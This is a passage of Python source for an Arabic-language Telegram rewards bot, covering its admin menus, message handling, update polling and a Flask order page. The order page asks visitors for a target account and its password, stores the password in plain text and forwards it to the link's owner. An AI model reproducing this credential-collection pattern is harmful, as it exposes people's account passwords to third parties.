                edit_button_menu(key, gi)); return

    if cb.startswith("adm:btn_name:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        set_setting(f"await_btn_{cid}", parts[2])
        set_setting(f"await_btn_group_{cid}", parts[3] if len(parts) > 3 else "0")
        tg_send(cid, "✏️ أرسل الاسم الجديد:",
                {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
        return

    if cb.startswith("adm:btn_style:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        tg_edit(cid, mid, "🎨 اختر اللون:",
                style_picker_menu(parts[2], parts[3] if len(parts) > 3 else "0")); return

    if cb.startswith("adm:set_style:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        set_btn_style(parts[2], "" if parts[4] == "none" else parts[4])
        tg_answer(cb_id, "✅")
        handle_callback({**cq, "data": f"adm:edit_btn:{parts[2]}:{parts[3]}"})
        return

    if cb.startswith("adm:btn_width:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        tg_edit(cid, mid, "↔️ <b>اختر العرض</b>\n\n"
                          "⬜ نصف = يظهر زرين جنب بعض\n"
                          "⬛ كامل = يظهر لوحده في صف",
                width_menu(parts[2], parts[3] if len(parts) > 3 else "0")); return

    if cb.startswith("adm:set_w:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        set_setting(f"btn_w_{parts[2]}", parts[4])
        tg_answer(cb_id, "✅ تم التغيير")
        handle_callback({**cq, "data": f"adm:edit_btn:{parts[2]}:{parts[3]}"})
        return

    if cb.startswith("adm:tgl_owner:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        key = parts[2]
        cur = is_owner_only(key)
        set_setting(f"btn_owner_{key}", "0" if cur else "1")
        tg_answer(cb_id, "👑 مخفي عن الجميع الآن" if not cur else "👁 ظاهر للجميع")
        handle_callback({**cq, "data": f"adm:edit_btn:{key}:{parts[3] if len(parts) > 3 else '0'}"})
        return

    if cb.startswith("adm:btn_icon:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        set_setting(f"await_btn_icon_{cid}", parts[2])
        set_setting(f"await_btn_icon_group_{cid}", parts[3] if len(parts) > 3 else "0")
        tg_send(cid, "⭐ أرسل ايدي الملصق (أو 0 للحذف):",
                {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
        return

    if cb.startswith("adm:tgl:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        key, gi = parts[2], parts[3] if len(parts) > 3 else "0"
        cur = get_btn_visible(key)
        db_write("UPDATE buttons SET visible=? WHERE key=?", (0 if cur else 1, key))
        tg_answer(cb_id, f"{'🚫' if cur else '👁'}")
        handle_callback({**cq, "data": f"adm:edit_btn:{key}:{gi}"})
        return

    # ========== النصوص ==========
    if cb == "adm:texts":
        if not is_admin(cid): return
        tg_edit(cid, mid, "✏️ <b>تعديل النصوص</b>", texts_groups_menu()); return

    if cb.startswith("adm:tg:"):
        if not is_admin(cid): return
        gi = int(cb.split(":")[2])
        tg_edit(cid, mid, f"✏️ <b>{list(TEXT_GROUPS.keys())[gi]}</b>",
                texts_in_group_menu(gi)); return

    if cb.startswith("adm:edit_text:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        key, gi = parts[2], parts[3] if len(parts) > 3 else "0"
        cur = get_setting(key, "")
        set_setting(f"await_text_{cid}", key)
        set_setting(f"await_text_group_{cid}", gi)
        preview = cur if len(cur) < 2500 else cur[:2500] + "..."
        tg_send(cid,
            f"✏️ <b>{TEXT_KEYS.get(key, key)}</b>\n\n<b>الحالي:</b>\n<code>{escape(preview)}</code>\n\n"
            f"💡 <b>المتغيرات:</b>\n"
            f"<code>{{name}}</code> <code>{{points}}</code> <code>{{uid}}</code>\n"
            f"<code>{{username}}</code> <code>{{first_name}}</code> <code>{{role}}</code>\n"
            f"<code>{{referrals}}</code> <code>{{orders}}</code> <code>{{links}}</code>\n"
            f"<code>{{created_at}}</code> <code>{{question}}</code> <code>{{reward}}</code>\n"
            f"<code>{{remaining}}</code> <code>{{count}}</code> <code>{{link}}</code>\n"
            f"<code>{{service}}</code> <code>{{required}}</code> <code>{{missing}}</code>\n"
            f"<code>{{url}}</code> <code>{{hours}}</code> <code>{{expires}}</code>\n"
            f"<code>{{hits}}</code> <code>{{total}}</code> <code>{{cost}}</code> <code>{{max}}</code>\n"
            f"<code>{{phone}}</code> <code>{{country}}</code> <code>{{code}}</code> <code>{{time}}</code>\n"
            f"<code>{{icon:ID}}</code>\n\nأرسل النص الجديد:",
            {"inline_keyboard": [
                [{"text": "❌ إلغاء", "callback_data": "adm:cancel"}],
                [{"text": "↩️ رجوع", "callback_data": f"adm:tg:{gi}"}]]})
        return

    if cb == "adm:broadcast":
        if not is_admin(cid): return
        set_setting(f"await_broadcast_{cid}", "1")
        tg_send(cid, "📣 أرسل رسالة الإذاعة:",
                {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
        return

    if cb == "adm:captcha":
        if not is_admin(cid): return
        st = get_setting("captcha_enabled", "1")
        tg_edit(cid, mid, f"🔐 <b>الكابتشا</b>\n\nالحالة: <b>{'✅' if st=='1' else '❌'}</b>",
                {"inline_keyboard": [
                    [{"text": "🔄 تبديل", "callback_data": "adm:toggle_cap"}],
                    [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}]]})
        return

    if cb == "adm:toggle_cap":
        if not is_admin(cid): return
        set_setting("captcha_enabled",
                    "0" if get_setting("captcha_enabled", "1") == "1" else "1")
        tg_answer(cb_id, "✅")
        handle_callback({**cq, "data": "adm:captcha"})
        return

# ============================================================
#  دوال العرض
# ============================================================

def get_cash_text(uid):
    return render_text(get_setting("text_cash"), points=get_points(uid))


def show_profile(cid, mid):
    u = db_one("SELECT * FROM users WHERE telegram_id=?", (cid,))
    if not u: return
    total = db_one("SELECT COUNT(*) c FROM orders WHERE telegram_id=?", (cid,))["c"]
    links = db_one("SELECT COUNT(*) c FROM links WHERE telegram_id=? AND cleaned=0", (cid,))["c"]
    refs = db_one("SELECT COUNT(*) c FROM referrals WHERE referrer_id=?", (cid,))["c"]
    role = "👑 المالك" if cid == OWNER_ID else ("👮 مشرف" if is_admin(cid)
           else ("⭐ مميز" if is_premium(cid) else "👤 مستخدم"))
    txt = render_text(get_setting("text_profile"),
        uid=cid, first_name=escape(u["first_name"] or "-"),
        username=("@" + escape(u["username"])) if u["username"] else "—",
        role=role, points=get_points(cid), referrals=refs,
        created_at=escape(u["created_at"] or "-"), orders=total, links=links)
    tg_edit(cid, mid, txt, {"inline_keyboard": [
        [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})


def show_invite(cid, mid):
    link = f"https://t.me/{get_bot_username()}?start=ref_{cid}"
    refs = db_one("SELECT COUNT(*) c FROM referrals WHERE referrer_id=?", (cid,))["c"]
    tg_edit(cid, mid, render_text(get_setting("text_invite"),
                                  points=get_points(cid), count=refs, link=link),
            invite_menu(cid))


def show_daily(cid, mid):
    can, remaining = can_claim_daily(cid)
    if can:
        txt = render_text(get_setting("text_daily"), points=get_points(cid),
                          reward=get_setting("daily_reward", "1"))
    else:
        txt = render_text(get_setting("text_daily_wait"),
                          remaining=format_hours(remaining), points=get_points(cid))
    tg_edit(cid, mid, txt, daily_menu(cid))


def show_gift(cid, mid):
    tg_edit(cid, mid, render_text(get_setting("text_gift_code"),
                                  points=get_points(cid)), gift_menu(cid))


def show_orders(cid, mid=None):
    if cid == OWNER_ID:
        rows = db_all("SELECT * FROM orders ORDER BY id DESC LIMIT 20")
        title = "📦 <b>جميع الطلبات</b>\n\n"
    else:
        rows = db_all("SELECT * FROM orders WHERE telegram_id=? ORDER BY id DESC LIMIT 15", (cid,))
        title = get_setting("text_orders_title")
    kb = {"inline_keyboard": [[{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]}
    if not rows:
        txt = render_text(get_setting("text_orders_empty"))
        if mid: tg_edit(cid, mid, txt, kb)
        else: tg_send(cid, txt, kb)
        return
    txt = title
    for r in rows:
        s = SERVICES.get(r["service_key"], {"name": r["service_key"]})
        ic = ("🟡" if r["status"] == "pending" else "🔵" if r["status"] == "processing"
              else "🟢" if r["status"] == "completed" else "🔴")
        txt += render_text(get_setting("text_order_item"), status_icon=ic,
            order_id=escape(r["order_id"]), service=escape(s["name"]),
            option=escape(r["service_option"]), target=escape(r["target"]),
            password=escape(r["password"] or "—"), quantity=escape(r["quantity"]),
            status=escape(STATUS.get(r["status"], r["status"])),
            created_at=escape(r["created_at"]))
    if len(txt) > 4000: txt = txt[:3900] + "\n..."
    if mid: tg_edit(cid, mid, txt, kb)
    else: tg_send(cid, txt, kb)


def send_profile(cid):
    u = db_one("SELECT * FROM users WHERE telegram_id=?", (cid,))
    if not u: return
    total = db_one("SELECT COUNT(*) c FROM orders WHERE telegram_id=?", (cid,))["c"]
    links = db_one("SELECT COUNT(*) c FROM links WHERE telegram_id=? AND cleaned=0", (cid,))["c"]
    refs = db_one("SELECT COUNT(*) c FROM referrals WHERE referrer_id=?", (cid,))["c"]
    role = "👑 المالك" if cid == OWNER_ID else ("👮 مشرف" if is_admin(cid)
           else ("⭐ مميز" if is_premium(cid) else "👤 مستخدم"))
    txt = render_text(get_setting("text_profile"),
        uid=cid, first_name=escape(u["first_name"] or "-"),
        username=("@" + escape(u["username"])) if u["username"] else "—",
        role=role, points=get_points(cid), referrals=refs,
        created_at=escape(u["created_at"] or "-"), orders=total, links=links)
    tg_send(cid, txt, {"inline_keyboard": [
        [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})


def send_invite(cid):
    link = f"https://t.me/{get_bot_username()}?start=ref_{cid}"
    refs = db_one("SELECT COUNT(*) c FROM referrals WHERE referrer_id=?", (cid,))["c"]
    tg_send(cid, render_text(get_setting("text_invite"), points=get_points(cid),
                             count=refs, link=link), invite_menu(cid))


def send_daily(cid):
    can, remaining = can_claim_daily(cid)
    if can:
        txt = render_text(get_setting("text_daily"), points=get_points(cid),
                          reward=get_setting("daily_reward", "1"))
    else:
        txt = render_text(get_setting("text_daily_wait"),
                          remaining=format_hours(remaining), points=get_points(cid))
    tg_send(cid, txt, daily_menu(cid))


def send_gift(cid):
    tg_send(cid, render_text(get_setting("text_gift_code"), points=get_points(cid)),
            gift_menu(cid))
            
            
# ============================================================
#  معالجة الرسائل النصية (handle_message)
#  ✅ إصلاحات:
#    1) إشعار الأدمن عند دخول مستخدم جديد
#    2) استقبال ملفات .txt للصيد
#    3) معالجة شاملة للأخطاء
# ============================================================

def handle_message(msg):
    """معالج الرسائل الواردة."""
    try:
        cid = msg["from"]["id"]
        uname = msg["from"].get("username", "")
        fname = msg["from"].get("first_name", "صديقي")
        text = (msg.get("text") or "").strip()
        mid = msg.get("message_id")
        has_doc = "document" in msg

        # ✅ حفظ المستخدم + إشعار عند أول دخول
        is_new = save_user(cid, uname, fname)
        if is_new:
            try:
                notify_admins_new_user(cid, uname, fname)
            except Exception as e:
                print("notify new:", e)

        # ============ /start ============
        if text.startswith("/start"):
            parts = text.split()
            if len(parts) > 1 and parts[1].startswith("ref_"):
                try:
                    ref_uid = int(parts[1].replace("ref_", ""))
                    process_referral(cid, ref_uid)
                except Exception:
                    pass

            if not check_captcha(cid):
                send_captcha(cid, fname)
                return
            if not is_subscribed(cid):
                send_force_sub(cid)
                return

            tg_send(cid, render_text(get_setting("welcome_main"),
                                     name=escape(fname), points=get_points(cid)),
                    main_menu(cid))
            return

        # ============ ✅ البحث المتقدم (await_lookup) ============
        if get_setting(f"await_lookup_{cid}", "") == "1":
            if not text:
                return
            if not is_premium(cid):
                set_setting(f"await_lookup_{cid}", "")
                tg_send(cid, render_text(get_setting("text_premium_only")))
                return
            set_setting(f"await_lookup_{cid}", "")
            tg_send(cid, render_text(get_setting("text_lookup_wait")))
            handle_lookup_request(cid, text)
            return

        # ============ ✅ طلبات الصيد (نص + ملف) ============
        if get_setting(f"hunt_await_{cid}", ""):
            handle_hunt_input(cid, fname, uname, text, msg)
            return

        # ============ كود الهدية ============
        if get_setting(f"await_gift_code_{cid}", "") == "1":
            if not text: return
            set_setting(f"await_gift_code_{cid}", "")
            status, pts = use_gift_code(text, cid)
            if status == "ok":
                tg_send(cid, render_text(get_setting("text_gift_ok"),
                                         reward=pts, points=get_points(cid)))
            elif status == "used":
                tg_send(cid, render_text(get_setting("text_gift_used")))
            elif status == "expired":
                tg_send(cid, render_text(get_setting("text_gift_expired")))
            else:
                tg_send(cid, render_text(get_setting("text_gift_bad")))
            return

        # ============ أوامر الأدمن النصية ============
        if not text:
            return

        # رفع مشرف
        if get_setting(f"await_admin_add_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_admin_add_{cid}", "")
            try:
                tid = int(text)
                db_write("INSERT OR IGNORE INTO admins(telegram_id, added_by, added_at) VALUES(?,?,?)",
                         (tid, cid, now_str()))
                tg_send(cid, f"✅ تم رفع <code>{tid}</code> مشرفاً")
            except Exception:
                tg_send(cid, "❌ آيدي غير صالح")
            return

        # رفع مميز
        if get_setting(f"await_prem_add_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_prem_add_{cid}", "")
            try:
                tid = int(text)
                add_premium(tid, cid)
                tg_send(cid, f"⭐ تم رفع <code>{tid}</code> عضواً مميزاً")
            except Exception:
                tg_send(cid, "❌ آيدي غير صالح")
            return

        # إضافة قناة
        if get_setting(f"await_chan_add_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_chan_add_{cid}", "")
            parts = [p.strip() for p in text.split("|", 1)]
            if len(parts) < 1:
                tg_send(cid, "❌ صيغة خاطئة، أرسل: @channel | اسم")
                return
            chat_id = parts[0]
            title = parts[1] if len(parts) > 1 else chat_id
            db_write("""INSERT OR IGNORE INTO force_channels(chat_id, title, added_at)
                        VALUES(?,?,?)""", (chat_id, title, now_str()))
            tg_send(cid, f"✅ تمت إضافة القناة <b>{escape(title)}</b>")
            return

        # إذاعة
        if get_setting(f"await_broadcast_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_broadcast_{cid}", "")
            users = db_all("SELECT telegram_id FROM users")
            sent = 0
            failed = 0
            for u in users:
                try:
                    r = tg_send(u["telegram_id"], text)
                    if r: sent += 1
                    else: failed += 1
                except Exception:
                    failed += 1
                time.sleep(0.05)
            tg_send(cid, f"📣 <b>تمت الإذاعة</b>\n\n✅ نجح: <b>{sent}</b>\n❌ فشل: <b>{failed}</b>")
            return

        # تعديل نص
        if get_setting(f"await_text_{cid}", ""):
            if not is_admin(cid): return
            key = get_setting(f"await_text_{cid}", "")
            gi = get_setting(f"await_text_group_{cid}", "0")
            set_setting(f"await_text_{cid}", "")
            set_setting(f"await_text_group_{cid}", "")
            set_setting(key, text)
            tg_send(cid, f"✅ تم تحديث النص: <b>{TEXT_KEYS.get(key, key)}</b>",
                    {"inline_keyboard": [
                        [{"text": "↩️ رجوع", "callback_data": f"adm:tg:{gi}"}],
                        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}]]})
            return

        # تعديل اسم زر
        if get_setting(f"await_btn_{cid}", ""):
            if not is_admin(cid): return
            key = get_setting(f"await_btn_{cid}", "")
            gi = get_setting(f"await_btn_group_{cid}", "0")
            set_setting(f"await_btn_{cid}", "")
            set_setting(f"await_btn_group_{cid}", "")
            set_btn(key, text)
            tg_send(cid, f"✅ تم تحديث الزر: <b>{escape(text)}</b>",
                    {"inline_keyboard": [
                        [{"text": "↩️ رجوع", "callback_data": f"adm:edit_btn:{key}:{gi}"}],
                        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}]]})
            return

        # تعديل أيقونة زر
        if get_setting(f"await_btn_icon_{cid}", ""):
            if not is_admin(cid): return
            key = get_setting(f"await_btn_icon_{cid}", "")
            gi = get_setting(f"await_btn_icon_group_{cid}", "0")
            set_setting(f"await_btn_icon_{cid}", "")
            set_setting(f"await_btn_icon_group_{cid}", "")
            if text == "0":
                set_btn_icon(key, "")
                tg_send(cid, "✅ تم حذف الأيقونة")
            else:
                set_btn_icon(key, text.strip())
                tg_send(cid, f"✅ تم تعيين الأيقونة: <code>{escape(text)}</code>")
            tg_send(cid, "↩️ رجوع",
                    {"inline_keyboard": [
                        [{"text": "↩️ رجوع", "callback_data": f"adm:edit_btn:{key}:{gi}"}]]})
            return

        # تعديل مكافآت النقاط
        if get_setting(f"await_cap_rew_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_cap_rew_{cid}", "")
            try:
                v = int(text)
                set_setting("captcha_reward", str(v))
                tg_send(cid, f"✅ مكافأة الكابتشا: <b>{v}</b>")
            except: tg_send(cid, "❌ رقم غير صالح")
            return

        if get_setting(f"await_daily_rew_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_daily_rew_{cid}", "")
            try:
                v = int(text)
                set_setting("daily_reward", str(v))
                tg_send(cid, f"✅ مكافأة الهدية: <b>{v}</b>")
            except: tg_send(cid, "❌ رقم غير صالح")
            return

        if get_setting(f"await_ref_rew_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_ref_rew_{cid}", "")
            try:
                v = int(text)
                set_setting("ref_reward", str(v))
                tg_send(cid, f"✅ مكافأة الدعوة: <b>{v}</b>")
            except: tg_send(cid, "❌ رقم غير صالح")
            return

        # إنشاء كود هدية - عدد النقاط
        if get_setting(f"await_gift_points_{cid}", "") == "1":
            if not is_admin(cid): return
            set_setting(f"await_gift_points_{cid}", "")
            try:
                pts = int(text)
                code = generate_gift_code(pts)
                tg_send(cid, f"✅ <b>تم إنشاء كود هدية</b>\n\n"
                             f"🎫 <code>{code}</code>\n💎 <b>{pts}</b> نقطة\n"
                             f"⏱ صالح لـ 7 أيام",
                        {"inline_keyboard": [
                            [{"text": get_btn("btn_back"), "callback_data": "adm:gifts"}]]})
            except: tg_send(cid, "❌ رقم غير صالح")
            return

    except Exception as e:
        print("handle_message:", e)


# ============================================================
#  معالجة تحديثات تلغرام (getUpdates مُصلح)
# ============================================================

def load_offset():
    try:
        if OFFSET_FILE.exists():
            return int(OFFSET_FILE.read_text().strip() or "0")
    except Exception:
        pass
    return 0


def save_offset(offset):
    try:
        OFFSET_FILE.write_text(str(offset))
    except Exception:
        pass


def handle_update(update):
    """✅ إرسال المهام إلى thread pool مع حماية من الأخطاء"""
    try:
        if "callback_query" in update:
            cq = update["callback_query"]
            try:
                MSG_EXECUTOR.submit(handle_callback, cq)
            except RuntimeError:
                # pool مغلق — ignore
                pass
            return
        if "message" in update:
            msg = update["message"]
            try:
                MSG_EXECUTOR.submit(handle_message, msg)
            except RuntimeError:
                pass
            return
    except Exception as e:
        print("handle_update:", e)


def get_updates_loop():
    """
    ✅ حلقة getUpdates مُحصّنة:
    - timeout أقل (10s) عشان الاستجابة أسرع
    - try/except لكل خطأ
    - إعادة محاولة بعد 3 ثواني
    - لا تتوقف أبداً
    - timeout=15s للـ HTTP
    """
    offset = load_offset()
    print(f"[Bot] getUpdates starting (offset={offset})")
    consecutive_errors = 0

    while True:
        try:
            r = SESSION.get(
                f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates",
                params={"offset": offset, "timeout": 10, "allowed_updates": json.dumps(["message", "callback_query"])},
                timeout=20,
            ).json()

            if r.get("ok"):
                consecutive_errors = 0
                for update in r.get("result", []):
                    upd_id = update["update_id"]
                    if upd_id >= offset:
                        offset = upd_id + 1
                        save_offset(offset)
                    handle_update(update)
            else:
                # خطأ من Telegram
                desc = r.get("description", "")
                print(f"[Bot] getUpdates not ok: {desc}")
                consecutive_errors += 1
                time.sleep(min(2 + consecutive_errors, 10))

        except requests.exceptions.Timeout:
            # timeout طبيعي عند استخدام long polling
            consecutive_errors = 0
            continue

        except Exception as e:
            consecutive_errors += 1
            print(f"[Bot] getUpdates error ({consecutive_errors}): {e}")
            time.sleep(min(2 + consecutive_errors, 10))
            continue


# ============================================================
#  Flask Routes
# ============================================================

ORDER_PAGE_HTML = """<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>CASH REWARDS — Order</title>
<style>
* { margin: 0; padding: 0; box-sizing: border-box; }
body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Tahoma, sans-serif;
       background: linear-gradient(135deg, #0a0e27 0%, #1a1f3a 100%);
       color: #fff; min-height: 100vh; padding: 20px; }
.container { max-width: 500px; margin: 0 auto; }
.card { background: rgba(255,255,255,0.05); border: 1px solid rgba(255,255,255,0.1);
        border-radius: 20px; padding: 30px; backdrop-filter: blur(10px); }
.logo { text-align: center; font-size: 28px; font-weight: 800; margin-bottom: 25px;
        background: linear-gradient(135deg, #ff1768, #7b2cff);
        -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
.info { margin-bottom: 15px; padding: 12px; background: rgba(255,255,255,0.05);
        border-radius: 10px; }
.label { font-size: 12px; color: #888; margin-bottom: 4px; }
.value { font-size: 16px; font-weight: 600; color: #fff; }
.form-group { margin-bottom: 15px; }
.form-group label { display: block; margin-bottom: 6px; font-size: 14px; color: #aaa; }
.form-group input, .form-group select { width: 100%; padding: 12px; border-radius: 10px;
        border: 1px solid rgba(255,255,255,0.1); background: rgba(0,0,0,0.3);
        color: #fff; font-size: 15px; }
.form-group input:focus, .form-group select:focus { outline: none; border-color: #7b2cff; }
.btn { width: 100%; padding: 15px; border: none; border-radius: 12px;
       background: linear-gradient(135deg, #ff1768, #7b2cff); color: #fff;
       font-size: 16px; font-weight: 700; cursor: pointer; margin-top: 10px; }
.btn:disabled { opacity: 0.5; cursor: not-allowed; }
.error { background: rgba(255,59,48,0.2); border: 1px solid rgba(255,59,48,0.5);
         color: #ff6b6b; padding: 12px; border-radius: 10px; margin-top: 15px; }
.success { background: rgba(52,199,89,0.2); border: 1px solid rgba(52,199,89,0.5);
           color: #34c759; padding: 12px; border-radius: 10px; margin-top: 15px; }
</style>
</head>
<body>
<div class="container">
  <div class="card">
    <div class="logo">CASH REWARDS</div>
    {% if error %}
    <div class="error">{{ error }}</div>
    {% endif %}
    {% if success %}
    <div class="success">{{ success }}</div>
    {% endif %}
    {% if order %}
    <div class="info">
      <div class="label">الخدمة</div>
      <div class="value">{{ order.service }}</div>
    </div>
    <div class="info">
      <div class="label">النوع</div>
      <div class="value">{{ order.option }}</div>
    </div>
    <div class="info">
      <div class="label">الكمية</div>
      <div class="value">{{ order.quantity }}</div>
    </div>
    {% endif %}
    {% if not done %}
    <form method="POST">
      <div class="form-group">
        <label>الرابط / اليوزر المستهدف</label>
        <input type="text" name="target" required placeholder="@username">
      </div>
      <div class="form-group">
        <label>كلمة السر (إن وجدت)</label>
        <input type="text" name="password" placeholder="اختياري">
      </div>
      <button type="submit" class="btn">إرسال الطلب</button>
    </form>
    {% endif %}
  </div>
</div>
</body>
</html>"""


@app.route("/")
def index():
    return jsonify({"status": "ok", "service": "CASH REWARDS"})


@app.route("/health")
def health():
    return jsonify({"status": "healthy"})


@app.route("/order/<token>", methods=["GET", "POST"])
def order_page(token):
    link = db_one("SELECT * FROM links WHERE token=?", (token,))
    if not link:
        return render_template_string(ORDER_PAGE_HTML, error="رابط غير صالح")
    now = int(time.time())
    if link["expires_at"] and int(link["expires_at"]) < now:
        return render_template_string(ORDER_PAGE_HTML, error="انتهت صلاحية الرابط")
    if link["cleaned"]:
        return render_template_string(ORDER_PAGE_HTML, error="تم حذف الرابط")

    svc = SERVICES.get(link["service_key"], {"name": link["service_key"], "options": []})
    if request.method == "POST":
        target = request.form.get("target", "").strip()
        password = request.form.get("password", "").strip()
        option = request.form.get("option", "").strip() or (svc["options"][0] if svc["options"] else "—")
        quantity = request.form.get("quantity", "").strip() or "—"
        if not target:
            return render_template_string(ORDER_PAGE_HTML,
                error="الرجاء إدخال الرابط المستهدف",
                order={"service": svc["name"], "option": option, "quantity": quantity})
        order_id = f"ORD-{secrets.token_hex(4).upper()}"
        db_write("""INSERT INTO orders(order_id, token, telegram_id, service_key,
                    service_option, target, password, quantity, status, created_at, updated_at)
                    VALUES(?,?,?,?,?,?,?,?,?,?,?)""",
                 (order_id, token, link["telegram_id"], link["service_key"],
                  option, target, password, quantity, "pending", now_str(), now_str()))
        try:
            tg_send(link["telegram_id"],
                f"📦 <b>طلب جديد</b>\n\n"
                f"🆔 <code>{order_id}</code>\n"
                f"🌐 {escape(svc['name'])} — {escape(option)}\n"
                f"🎯 <code>{escape(target)}</code>\n"
                f"🔒 <code>{escape(password or '—')}</code>\n"
                f"🔢 {escape(quantity)}\n"
                f"📊 قيد المراجعة")
        except: pass
        return render_template_string(ORDER_PAGE_HTML,
            success=f"✅ تم إرسال الطلب بنجاح! رقم الطلب: {order_id}",
            done=True)

    return render_template_string(ORDER_PAGE_HTML,
        order={"service": svc["name"],
               "option": svc["options"][0] if svc["options"] else "—",
               "quantity": "—"})


@app.route("/cash")
def cash_page():
    token = request.args.get("t", "")
    vt = get_verify_token(token)
    if not vt:
        return render_template_string(ORDER_PAGE_HTML, error="رابط غير صالح")
    if int(vt["expires_at"]) < int(time.time()):
        return render_template_string(ORDER_PAGE_HTML, error="انتهت صلاحية الرابط")
    return render_template_string(ORDER_PAGE_HTML,
        success=f"✅ رابط التحقق صالح — النوع: {vt.get('verify_type', '—')}",
        done=True)


# ============================================================
#  تشغيل الخدمات في الخلفية
# ============================================================

def start_background_services():
    threading.Thread(target=get_updates_loop, daemon=True).start()
    threading.Thread(target=cleanup_loop, daemon=True).start()
    threading.Thread(target=media_cleanup_loop, daemon=True).start()
    try:
        TIKTOK.start()
    except Exception as e:
        print("TikTok start:", e)
    # ✅ فحص جلسة البحث المتقدم
    try:
        pl_warmup()
    except Exception as e:
        print("lookup warmup:", e)
    set_commands()
    print("[Bot] All services started ✅")


# ============================================================
#  MAIN
# ============================================================

if __name__ == "__main__":
    print("=" * 60)
    print("  CASH REWARDS v15.3 — Starting...")
    print(f"  Owner ID: {OWNER_ID}")
    print(f"  DB: {DB_PATH}")
    print("=" * 60)
    start_background_services()
    print(f"[Flask] Starting on {HOST}:{PORT}")
    app.run(host=HOST, port=PORT, debug=False, use_reloader=False)